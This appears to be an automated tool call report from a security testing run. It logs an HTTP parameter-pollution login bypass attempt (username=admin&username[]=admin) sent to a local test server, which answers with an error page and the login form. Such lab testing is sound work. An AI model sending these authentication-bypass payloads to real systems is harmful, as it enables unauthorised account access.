# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-3
- **Identifier**: login_hpp_param_pollution
- **Call ID**: 3JWtsa0AjsUidFp3pcAs1Nx0pho

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin&username[]=admin&password=x
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/login.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/login.php)
[info] request packet (290 bytes):
POST /login.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 42

username=admin&username[]=admin&password=x
[info] remote 127.0.0.1:8080 is open
[info] dns: 93ns, connect: 144.234µs, server: 2.948419ms, total: 3.44715ms
[info] response: HTTP/1.1 200 OK (body size: 536)
[info] request packet [size:290] saved to /home/djx/yakit-projects/temp/http-request-271278676.txt
[info] response packet [size:908] saved to /home/djx/yakit-projects/temp/http-response-1231468864.txt
[info] response packet (908 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:34:19 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Set-Cookie: PHPSESSID=2a5f1569a13b453828d691db7421328b; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 536

Error! 
<!-- The login form --> 
<form action="login.php" method="POST">
    <div class="form-group">
        <label for="user">Username:</label>
        <input type="text" class="form-control" id="username" name="username" required>
    </div>
    <div class="form-group">
        <label for="pwd">Password:</label>
        <input type="password" class="form-control" id="password" name="password" required>
    </div>
    <button type="submit" class="btn btn-default">Login</button>
</form>

<a href="/index.php">Back to index</a><br>
``````````

## STDERR

(empty)
